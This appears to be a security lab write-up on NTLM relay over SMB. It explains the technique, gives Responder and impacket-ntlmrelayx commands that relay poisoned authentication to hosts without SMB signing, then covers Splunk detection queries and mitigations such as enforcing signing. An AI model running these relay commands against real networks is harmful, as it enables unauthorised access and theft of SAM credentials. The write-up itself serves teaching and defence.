# Scenario 03 — SMB Relay

Instead of cracking a captured NetNTLM hash, **relay** it straight to another
host to authenticate as the victim — no password needed.

| | |
|---|---|
| **Technique** | NTLM relay over SMB |
| **MITRE ATT&CK** | [T1557.001](https://attack.mitre.org/techniques/T1557/001/) — LLMNR/NBT-NS Poisoning and SMB Relay |
| **Tool** | [`impacket-ntlmrelayx`](https://github.com/fortra/impacket) |
| **Precondition** | **SMB signing disabled** on the target |
| **Key signal** | Network logon (`4624` type 3) from an unexpected source |

## Context

**SMB** (Server Message Block) is the Windows file-sharing protocol — clients
read and write files on a server over it. In an NTLM relay, the attacker sits in
the middle (building on the [poisoning](../02-llmnr-poisoning/) from scenario 02):
the victim authenticates to the attacker, who **forwards** that authentication to
a *third* host and is accepted as the victim.

This works only when **SMB signing is not enforced** — signing cryptographically
binds the authentication to the session, so a relayed copy is rejected. Check
signing status during [enumeration](../../enumeration/) (CrackMapExec reports it).

```
Victim ──auth──► Attacker (MITM) ──relayed auth──► Target server
                                                    (access as the victim)
```

## Attack

**1. Build a relay target list** — hosts with SMB signing disabled.

**2. Turn off Responder's SMB/HTTP servers** (so it poisons but doesn't answer
the auth itself), then run ntlmrelayx to forward captured auth to the target:

```bash
# /etc/responder/Responder.conf  →  SMB = Off, HTTP = Off
sudo responder -I eth0 -dwv

sudo impacket-ntlmrelayx -tf targets.txt -smb2support
```

When a poisoned victim authenticates, ntlmrelayx relays it to a target in
`targets.txt` and — if signing is off — executes as the victim (dumping the SAM,
running a command, etc.).

## Detection in Splunk

```spl
index=endpoint EventCode=4624 Logon_Type=3
| stats count by Account_Name, Workstation_Name, Source_Network_Address
```

Tell-tale signs:

- A successful **network logon (4624, type 3)** whose `Source_Network_Address`
  is the attacker, not the account's usual host.
- An account authenticating to a server it has no business touching.
- Correlate with Sysmon Event ID 3 (network connection) to the relay target.

## Mitigation

- **Enforce SMB signing** on all hosts (GPO: *Microsoft network server: Digitally
  sign communications (always)*). This alone defeats the relay.
- **Disable LLMNR/NBT-NS** to remove the poisoning step that feeds it.
- **Disable NTLM** where feasible; prefer Kerberos.
- **Account tiering** so a relayed low-priv account can't reach high-value hosts.
